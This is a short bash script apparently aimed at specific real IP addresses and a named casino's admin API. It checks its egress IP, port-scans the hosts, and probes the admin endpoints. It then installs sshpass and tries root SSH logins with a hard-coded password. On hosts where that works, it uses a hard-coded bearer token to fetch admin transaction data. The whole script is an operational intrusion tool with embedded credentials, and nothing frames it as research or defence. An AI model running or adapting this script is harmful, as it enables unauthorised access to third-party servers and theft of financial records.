#!/bin/bash
set +e
BPK='y$13$MEhUtw.W3H4Q3lH.C0rRIeCAEtrFfRzxOY.VMQ'
APK="$BPK"
echo "==ZZ EGRESS=="
curl -sS -m 10 https://api.ipify.org; echo
echo "==ZZ TCP=="
for hp in 46.101.31.234:22 46.101.15.209:22 144.126.237.166:22 143.110.165.26:22 64.227.39.155:22 139.59.165.210:22 64.227.43.52:22 209.97.141.21:22 46.101.88.160:22 46.101.88.160:8443 143.198.151.43:22 143.198.151.43:21 46.101.15.209:80 46.101.31.234:80; do
  h=${hp%:*}; p=${hp#*:}
  timeout 6 bash -c "echo > /dev/tcp/$h/$p" 2>/dev/null && echo "OPEN $hp" || echo "CLOSED $hp"
done
echo "==ZZ HTTP209=="
curl -s -m 10 -o /tmp/z1 -w "root %{http_code} size=%{size_download}\n" http://46.101.15.209/
curl -s -m 10 -o /tmp/z2 -w "adm-def %{http_code} size=%{size_download}\n" -H "Host: admin.celsiuscasino.com" http://46.101.15.209/admin-api/default
head -c 200 /tmp/z2; echo
echo "==ZZ SSH TOOLS=="
sudo apt-get -qq update >/dev/null 2>&1
sudo apt-get -qq install -y sshpass >/dev/null 2>&1
echo "sshpass=$(command -v sshpass)"
for h in 46.101.31.234 46.101.15.209 144.126.237.166 143.110.165.26 64.227.39.155 139.59.165.210 64.227.43.52 209.97.141.21; do
  timeout 6 bash -c "echo > /dev/tcp/$h/22" 2>/dev/null || { echo "SSHSKIP $h port22-closed"; continue; }
  out=$(timeout 35 sshpass -p "$BPK" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=12 -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 root@$h 'echo ZZOK=$(hostname); id; curl -s -m 8 -o /tmp/za -w "ADMHTTP=%{http_code} SZ=%{size_download}" -H "Host: admin.celsiuscasino.com" -H "Authorization: Bearer VSndSVZBMQ8PtLmprbSUNrZMzC3siRBn" "http://46.101.15.209/admin-api/transactions?per-page=3"; echo; head -c 400 /tmp/za; echo' 2>&1 | tr '\n' '|' | cut -c1-900)
  echo "SSHRES $h :: $out"
done
echo "==ZZ DONE=="
